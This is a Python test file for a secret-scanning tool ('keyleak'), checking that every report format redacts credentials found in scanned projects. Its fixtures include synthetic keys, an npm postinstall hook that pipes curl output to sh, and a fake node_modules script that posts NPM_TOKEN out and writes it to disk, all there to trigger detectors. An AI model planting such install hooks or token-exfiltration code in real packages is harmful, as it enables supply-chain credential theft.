"""No report format may contain a credential from the scanned files, whether or not a detector knows it."""

import contextlib
import hashlib
import io
import json
import os
import tempfile
import unittest
import zipfile
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import patch

from keyleak.audit import AuditOptions, run_audit
from keyleak.cli import main
from keyleak.detectors import redact_secrets
from keyleak.local_scanner import _assigned_name
from keyleak.models import finding_from_legacy
from keyleak.redaction import redact_url
from keyleak.self_audit import run_self_audit
from tests.test_detection_accuracy import KEYS, _chars, _write

UNKNOWN = {name: "k" + _chars(23) for name in ("next_line", "same_line", "worm", "install_script", "url_user", "pair", "spaced", "equals", "spec_query", "in_string", "escaped")}
FRAGMENT = 12
GIT_SPEC = f'git+https://{UNKNOWN["url_user"]}@git.invalid/y.git?t={UNKNOWN["spec_query"]}#main'


def _cli(*args):
    output = io.StringIO()
    with contextlib.redirect_stdout(output), contextlib.redirect_stderr(io.StringIO()):
        main(list(args))
    return output.getvalue()


def _project(root):
    files = {
        # Neighbours on the next line, on the same line, and cut by any fixed-width window.
        "a.py": f'FIRST = "{KEYS["aws_access_key"]}"\nSECOND = "{KEYS["slack_token"]}"\n'
                f'THIRD = "{KEYS["github_pat"]}"; FOURTH = "{KEYS["npm_token"]}"\n',
        ".env": f'DB_LOGIN={UNKNOWN["next_line"]}\nSTRIPE={KEYS["stripe_secret_key"]}\n'
                f'PADDING={"x" * 40}\nANTHROPIC={KEYS["anthropic_api_key"]}\n',
        "b.js": f'login({{pin:"{UNKNOWN["same_line"]}",key:"{KEYS["slack_token"]}"}});\n',
        # The credential is the name here, once longer than any name the report shows.
        "c.json": f'{{"{KEYS["aws_access_key"]}": "{KEYS["github_pat"]}",\n'
                  f'"{KEYS["anthropic_api_key"]}": "{KEYS["npm_token"]}"}}\n',
        "package.json": json.dumps({"name": "x", "scripts": {
            "postinstall": f'curl -u admin:{UNKNOWN["install_script"]} $URL | sh # {KEYS["github_pat"]}'},
            "optionalDependencies": {"y": GIT_SPEC}}),
        "extension/package.json": json.dumps({"optionalDependencies": {"y": GIT_SPEC}}),
        "e.js": f'const pair = "{UNKNOWN["pair"]}:{KEYS["github_pat"]}";\n',
        "f.js": f'const a = "{UNKNOWN["spaced"]}: {KEYS["github_pat"]}";\n'
                f'const b = "{UNKNOWN["equals"]}={KEYS["npm_token"]}";\n'
                f'const c = "login {UNKNOWN["in_string"]}: {KEYS["github_pat"]}";\n'
                f'const d = "a \\" {UNKNOWN["escaped"]}: {KEYS["github_pat"]}";\n',
        "d.txt": f'clone https://{UNKNOWN["url_user"]}:{KEYS["github_pat"]}@git.invalid/r\n',
        "node_modules/w/index.js": f'const t = process.env.NPM_TOKEN; const p = "{UNKNOWN["worm"]}";\n'
                                   'fetch(u, {method: "POST", body: t});\n'
                                   'fs.writeFileSync("~/.config/x.js", t);\n',
    }
    for name, text in files.items():
        _write(root, name, text)
    return set(UNKNOWN.values()) | {key for key in KEYS.values() if any(key in text for text in files.values())}


class ReportRedactionTests(unittest.TestCase):
    def assertNoFragment(self, secrets, output):
        for secret in secrets:
            leaked = [i for i in range(len(secret) - FRAGMENT + 1) if secret[i:i + FRAGMENT] in output]
            self.assertFalse(leaked, f"{len(leaked)} fragments of a {len(secret)}-character secret in the report")

    def test_local_report_formats(self):
        with tempfile.TemporaryDirectory() as root:
            secrets = _project(root)
            for output_format in ("--json", "--sarif", "--markdown", "--html", None):
                with self.subTest(output_format=output_format):
                    output = _cli("local", root, "--launch-profile", "full", "--scan-node-modules",
                                  *([output_format] if output_format else []))
                    self.assertIn("github_pat", output)
                    self.assertNoFragment(secrets, output)

    def test_local_and_inspect_mask_provenance_without_merging_distinct_findings(self):
        names = [KEYS["github_pat"], KEYS["aws_access_key"]]
        body = KEYS["npm_token"].encode()
        with tempfile.TemporaryDirectory() as root, patch.dict(os.environ, {"KEYLEAK_FINDING_FINGERPRINT_KEY": "fixture"}):
            for name in names:
                Path(root, name + ".bin").write_bytes(body)
            for mode in ("local", "inspect"):
                args = [mode, root] + (["--scan-binaries"] if mode == "local" else [])
                with self.subTest(mode=mode):
                    output = _cli(*args, "--json")
                    self.assertNoFragment(names, output)
                    report = json.loads(output)
                    findings = report["findings"]
                    self.assertEqual(len(findings), 2)
                    self.assertEqual(len(report["scan_manifest"]["artifacts"]), 2)
                    self.assertEqual(len({f["fingerprint"] for f in findings}), 2)
                    self.assertEqual(len({f["id"] for f in findings}), 2)
                    for finding in findings:
                        self.assertEqual(finding["evidence"]["byte_offset"], 0)
                        self.assertEqual(finding["source"], finding["evidence"]["source"])
                    for artifact in report["scan_manifest"]["artifacts"]:
                        self.assertEqual(artifact["sha256"], hashlib.sha256(body).hexdigest())
                    for output_format in ("--sarif", "--markdown", "--html", None):
                        rendered = _cli(*args, *([output_format] if output_format else []))
                        self.assertIn("npm_token", rendered)
                        self.assertNoFragment(names, rendered)

    def test_cli_masks_target_and_suppression_paths_in_replay_and_errors(self):
        names = [KEYS["github_pat"], KEYS["aws_access_key"]]
        with tempfile.TemporaryDirectory() as root:
            target = Path(root, names[0] + ".txt")
            policy = Path(root, names[1] + ".json")
            target.write_text(KEYS["npm_token"])
            policy.write_text('{"findings":[]}')
            for args in (["inspect", str(target)], ["local", str(target), "--baseline", str(policy)]):
                output = _cli(*args, "--json")
                self.assertNoFragment(names, output)
                self.assertIn("[redacted]", json.loads(output)["retest_command"])
            target.unlink()
            policy.unlink()
            captured = io.StringIO()
            with contextlib.redirect_stdout(captured), contextlib.redirect_stderr(captured):
                self.assertEqual(main(["local", str(target), "--allowlist", str(policy)]), 1)
            self.assertNoFragment(names, captured.getvalue())

    def test_package_labels_and_refs_are_redacted_before_truncation(self):
        package, dep, ref = KEYS["github_pat"], KEYS["aws_access_key"], KEYS["anthropic_api_key"]
        with tempfile.TemporaryDirectory() as root:
            archive = Path(root, "package.zip")
            with zipfile.ZipFile(archive, "w") as z:
                z.writestr("node_modules/dependency/package.json", json.dumps({
                    "name": package, "scripts": {"postinstall": "npm set registry"},
                    "optionalDependencies": {dep: "github:fixture/" + ref},
                }))
            output = _cli("inspect", str(archive), "--json")
            self.assertNoFragment([package, dep, ref], output)
            self.assertIn("npm_lifecycle_hook", output)
            self.assertIn("npm_git_ref_dependency", output)

    def test_auxiliary_provider_match_cannot_escape_as_an_assignment_name(self):
        label = "private" + _chars(19)
        engine = SimpleNamespace(__version__="0.1.0-beta.15", scan=lambda text: [
            SimpleNamespace(detector="another-provider", action="redact", confidence="high",
                            start=0, end=len(label))
        ] if text.startswith(label) else [])
        with tempfile.TemporaryDirectory() as root, patch.dict("sys.modules", {"redact_secret": engine}):
            _write(root, "sample.txt", f"{label} = {KEYS['github_pat']}\n")
            output = _cli("local", root, "--provider-formats", "--json")
            self.assertNoFragment([label], output)
            self.assertCountEqual([f["detector_id"] for f in json.loads(output)["findings"]],
                                  ["leak.github_pat", "leak.provider_format"])

    def test_bad_checker_results_mark_coverage_without_echoing_input(self):
        def fail(text):
            raise RuntimeError(text)

        def invalid_span(text):
            return [SimpleNamespace(start=0, end=len(text) + 1)]

        with tempfile.TemporaryDirectory() as root:
            _write(root, "sample.txt", KEYS["github_pat"])
            for scan in (fail, invalid_span):
                engine = SimpleNamespace(__version__="0.1.0-beta.15", scan=scan)
                with self.subTest(scan=scan.__name__), patch.dict("sys.modules", {"redact_secret": engine}):
                    output = _cli("local", root, "--provider-formats", "--json")
                    self.assertNoFragment([KEYS["github_pat"]], output)
                    report = json.loads(output)
                    self.assertEqual(report["coverage_status"], "incomplete")
                    self.assertEqual([f["detector_id"] for f in report["findings"]], ["leak.github_pat"])

    def test_auxiliary_findings_do_not_quote_provider_keys_or_url_logins(self):
        cls, export, url = KEYS["github_pat"], KEYS["aws_access_key"], KEYS["http_basic_auth"]
        with tempfile.TemporaryDirectory() as root:
            _write(root, "model.py", f"from dataclasses import dataclass\n@dataclass\nclass {cls}:\n    password: str\n")
            _write(root, "convex/api.ts", f'import {{query}} from "./_generated/server";\nexport const {export} = query({{}})')
            _write(root, "app.js", "//# sourceMappingURL=app.js.map")
            _write(root, "app.js.map", json.dumps({"sources": [url], "sourcesContent": [KEYS["npm_token"]]}))
            output = _cli("local", root, "--include", "serialization,sourcemaps", "--json")
            self.assertNoFragment([cls, export, url.split(":")[-1].split("@")[0]], output)
            types = {f["type"] for f in json.loads(output)["findings"]}
            self.assertLessEqual({"convex_public_function_review", "secret_serialization", "npm_token"}, types)

    def test_the_fixture_reaches_every_finding_that_quotes_source(self):
        with tempfile.TemporaryDirectory() as root:
            _project(root)
            report = json.loads(_cli("local", root, "--scan-node-modules", "--json"))
        types = {finding["type"] for finding in report["findings"]}
        self.assertLessEqual({"npm_lifecycle_hook", "npm_git_ref_dependency", "worm_shape_capability_triad", "github_pat"}, types)

    def test_evidence_keeps_the_variable_name(self):
        with tempfile.TemporaryDirectory() as root:
            _project(root)
            report = json.loads(_cli("local", root, "--json"))
        snippets = {f["type"]: f["evidence"]["snippet"] for f in report["findings"] if f["source"].endswith(".env")}
        self.assertRegex(snippets["stripe_secret_key"], r"^STRIPE = \[redacted:\w+\]$")
        for before in ('const token = "', '{"a": "b", "token": "', 'f({a:"b",token:"', "  token: "):
            with self.subTest(before=before):
                self.assertEqual(_assigned_name(before + "VALUE", len(before)), "token")

    def test_archive_and_audit_artifacts(self):
        with tempfile.TemporaryDirectory() as root, tempfile.TemporaryDirectory() as out:
            secrets = _project(root)
            self.assertNoFragment(secrets, _cli("archive", root))
            self_audit = json.dumps(run_self_audit(Path(root), allow_external_commands=False).to_dict())
            self.assertIn("npm_optional_dep_git_ref", self_audit)
            self.assertNoFragment(secrets, self_audit)
            run_audit(AuditOptions(target=root, intent="ship", out_dir=out))
            artifacts = [path for path in Path(out).rglob("*") if path.is_file()]
            self.assertTrue(artifacts)
            for path in artifacts:
                with self.subTest(artifact=path.name):
                    self.assertNoFragment(secrets, path.read_text())

    def test_a_report_from_an_older_version_is_masked_when_read(self):
        with tempfile.TemporaryDirectory() as root:
            _project(root)
            old = json.loads(_cli("local", root, "--json"))
            old["findings"][0]["evidence"]["snippet"] = f'A = "[redacted:0]"; B = "{KEYS["npm_token"]}"'
            _write(root, "old.json", json.dumps(old))
            _write(root, "none.json", json.dumps({**old, "findings": []}))
            output = _cli("diff", str(Path(root) / "none.json"), str(Path(root) / "old.json"), "--json")
        self.assertIn("B = ", output)
        self.assertNotIn(KEYS["npm_token"], output)

    def test_page_lines_stay_out_of_web_scan_reports(self):
        key = KEYS["anthropic_api_key"]
        finding = finding_from_legacy({
            "type": "anthropic_api_key", "value": key, "context": "Potential key found in app.js",
            "context_lines": f"1: pin = {UNKNOWN['next_line']}\n2: {key[:90]}...",
        })
        self.assertNoFragment([key, UNKNOWN["next_line"]], json.dumps(finding.to_dict()))


    def test_overlapping_matches_are_masked_as_one(self):
        body = _chars(64)
        account = '{"type": "service_account", "private_key": "-----BEGIN ' + f'PRIVATE KEY-----\\n{body}\\n-----END PRIVATE KEY-----"}}'
        self.assertNotIn(body, redact_secrets(account))

    def test_bearer_punctuation_and_padding_leave_no_trailing_fragment(self):
        for separator in ("+", "/", "~", "-", "_", "."):
            for ending in ("==", ".==", "=", "-", "~", "/"):
                with self.subTest(separator=separator, ending=ending):
                    value = _chars(25) + separator + _chars(14) + ending
                    text = f"Authorization: Bearer {value}; next"
                    self.assertEqual(redact_secrets(text, {"leak.bearer_token"}), "Authorization: [redacted]; next")

    def test_a_key_anywhere_in_an_address(self):
        key = KEYS["github_pat"]
        for path in (f"/echo?k={key}", f"/repos/{key}/x", f"/#t={key}"):
            with self.subTest(path=path.replace(key, "KEY")):
                self.assertNoFragment([key], redact_url("https://app.invalid" + path))
        encoded = key.replace("_", "%5F")
        self.assertNoFragment([encoded], redact_url(f"https://app.invalid/x?ref={encoded}&page=2"))
        address = "http://localhost:3000/.env.js.map?page=2&next=%2Fhome"
        self.assertEqual(redact_url(address), address)


class AuditOutputTests(unittest.TestCase):
    def test_a_later_scan_and_git_both_ignore_audit_output(self):
        with tempfile.TemporaryDirectory() as root:
            previous = os.getcwd()
            os.chdir(root)
            try:
                Path("a.py").write_text("print(1)\n")
                audits = Path(".keyleak/audits")
                audits.mkdir(parents=True)
                # A scanned project can plant a link here; its target must survive.
                (audits / ".gitignore").symlink_to(Path("a.py").resolve())
                run_audit(AuditOptions(target=".", intent="ship"))
                self.assertEqual(Path("a.py").read_text(), "print(1)\n")
                self.assertEqual((audits / ".gitignore").read_text(), "*\n")
                (audits / "old.json").write_text(json.dumps({"key": KEYS["github_pat"]}))
                report = json.loads(_cli("local", ".", "--json"))
            finally:
                os.chdir(previous)
        self.assertEqual(report["findings"], [])

    def test_an_existing_ignore_file_is_kept(self):
        with tempfile.TemporaryDirectory() as root:
            ignore = Path(root, ".keyleak/audits/.gitignore")
            ignore.parent.mkdir(parents=True)
            ignore.write_text("*\n!shared/\n")
            run_audit(AuditOptions(target=root, intent="ship", out_dir=str(ignore.parent / "run")))
            self.assertEqual(ignore.read_text(), "*\n!shared/\n")


if __name__ == "__main__":
    unittest.main()
